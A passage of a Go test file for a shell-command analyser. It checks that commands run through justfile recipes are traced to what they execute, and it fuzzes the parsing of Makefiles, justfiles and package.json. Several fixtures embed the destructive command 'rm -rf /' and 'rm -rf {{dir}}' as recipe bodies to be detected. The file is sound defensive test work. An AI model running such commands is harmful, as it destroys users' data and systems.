		"too few":       {"a dir:\n    rm -rf {{dir}}\n", "just a", []string{"rm@just a"}, true},
		"systems":       {"[windows]\nb:\n    echo\n[unix]\nb:\n    rm -rf /\n", "just b", []string{"rm@just b"}, false},
		"duplicate":     {"set allow-duplicate-recipes\nb:\n    echo\nb:\n    rm -rf /\n", "just b", []string{"rm@just b"}, true},
	} {
		c := Shell(Bash, tc.code, "", scriptEnv(fakeFiles{jf: tc.file}))
		for _, w := range tc.want {
			if !slices.Contains(vias(c), w) {
				t.Errorf("%s: %s not in %v (%v)", name, w, vias(c), unresolved(c))
			}
		}
		if c.ScriptsUnresolved() != tc.partial {
			t.Errorf("%s: unresolved %v, want %v", name, unresolved(c), tc.partial)
		}
	}
	// Two justfiles in one folder: just refuses to choose.
	c := Shell(Bash, "just a", "", scriptEnv(fakeFiles{jf: "a:\n    echo\n", "/home/me/proj/.justfile": "a:\n    echo\n"}))
	if !c.ScriptsUnresolved() {
		t.Fatalf("two justfiles: %v", vias(c))
	}
}

// FuzzScriptFiles: no package.json, makefile or justfile, and no command
// line running it, makes the parser panic, hang or pass the bounds.
func FuzzScriptFiles(f *testing.F) {
	f.Add(`{"scripts": {"a": "npm run a"}}`, "npm run a")
	f.Add("all: b\n%: %.c\n\t$(CC) -c $< -o $@ $$x '$(Y)'\n", "make -C . -f Makefile all V=1")
	f.Add("a x='1' *y: (b x) && c\n    echo {{x}} {{{{ `ls`\nb z:\nc:\n    #!/bin/sh\n", "just a 2 3")
	f.Add("define X\nendef\n.ONESHELL:\nall: ; x $(shell y $(eval z))\n\t\\n", "make")
	f.Fuzz(func(t *testing.T, file, code string) {
		for _, name := range []string{"package.json", "Makefile", "justfile"} {
			c := Shell(Bash, code, "", scriptEnv(fakeFiles{"/home/me/proj/" + name: file}))
			if len(c.Scripts) > maxScriptRuns*(maxScriptDepth+1) {
				t.Fatalf("%d scripts", len(c.Scripts))
			}
		}
	})
}
